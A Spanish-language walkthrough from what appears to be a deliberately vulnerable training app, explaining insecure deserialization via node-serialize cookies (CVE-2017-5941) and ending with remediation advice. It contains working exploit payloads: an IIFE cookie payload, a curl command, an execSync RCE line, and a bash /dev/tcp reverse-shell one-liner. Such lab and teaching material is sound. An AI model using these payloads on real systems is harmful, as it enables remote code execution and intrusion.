# 📦 Deserialización insegura

**Dónde:** **Mi perfil → Apariencia** → la app guarda tus preferencias en la cookie `candela_prefs` = base64 de un objeto serializado con la librería **node-serialize**, y la lee con `GET /api/v1/preferences/theme`.

`node-serialize` serializa funciones como `"_$$ND_FUNC$$_function(){...}"` y al deserializar hace `eval('(' + código + ')')`. Si la función termina en `()` (IIFE), **se ejecuta** durante `unserialize()` (CVE-2017-5941).

### <a id="deser-rce"></a>RCE vía cookie ★★★★
**Objetivo:** leer la variable de entorno `CANDELA_DESER_FLAG`.

<details><summary>🧭 Ruta de explotación paso a paso</summary>

1. Guarda un tema y decodifica la cookie:
   ```
   eyJ0aGVtZSI6Im9zY3VybyIs... → {"theme":"oscuro","lang":"es","savedAt":"..."}
   ```
   El formato `{"k":"v"}` en base64 + la cabecera `X-Powered-By: Express` hacen pensar en node-serialize / funky-serialize / serialize-javascript.
2. Construye un objeto cuyo `theme` sea una función autoejecutable que **retorne** el dato:
   ```json
   {"theme":"_$$ND_FUNC$$_function(){return process.env.CANDELA_DESER_FLAG}()","lang":"es"}
   ```
3. Codifícalo en base64 y ponlo en la cookie:
   ```bash
   C=$(echo -n '{"theme":"_$$ND_FUNC$$_function(){return process.env.CANDELA_DESER_FLAG}()","lang":"es"}' | base64 -w0)
   curl -s localhost:3000/api/v1/preferences/theme -H "Cookie: candela_prefs=$C"
   ```
4. La respuesta refleja `theme` = valor retornado → flag.
5. RCE real (solo laboratorio):
   ```
   _$$ND_FUNC$$_function(){return require('child_process').execSync('id').toString()}()
   ```
   Reverse shell típica: `require('child_process').exec('bash -c "bash -i >& /dev/tcp/IP/4444 0>&1"')`.

</details>

**Remediación y buenas prácticas:** No deserialices datos que controla el cliente con librerías que reconstruyen funciones o tipos (`node-serialize`, `pickle`, `ObjectInputStream`, `BinaryFormatter`). Guarda las preferencias en el servidor o en JSON plano validado con un esquema. Si la cookie debe llevar estado, fírmala (HMAC) y verifícala antes de leerla. Corre el servicio con mínimo privilegio y sin secretos en variables de entorno accesibles al proceso web.

### Otros ecosistemas (ver checklist para payloads)
| Lenguaje | Formato/librería | Herramienta |
|---|---|---|
| Java | `ObjectInputStream` (`rO0AB` en base64, `aced0005` hex), XStream, Jackson polimórfico | ysoserial, Java Deserialization Scanner (Burp) |
| .NET | BinaryFormatter, ViewState sin MAC, Json.NET `TypeNameHandling` | ysoserial.net |
| PHP | `unserialize()` (`O:4:"User":...`), PHAR | PHPGGC |
| Python | `pickle` (`gASV...`), PyYAML `yaml.load` | `__reduce__` |
| Ruby | Marshal, YAML | gadget chains universales |
| Node | node-serialize, funcster, serialize-javascript + eval | IIFE |

**Remediación:** nunca deserializar datos del cliente con formatos que instancian tipos o ejecutan código; usar JSON plano con validación de esquema; firmar (HMAC) las cookies de estado; allowlist de tipos.
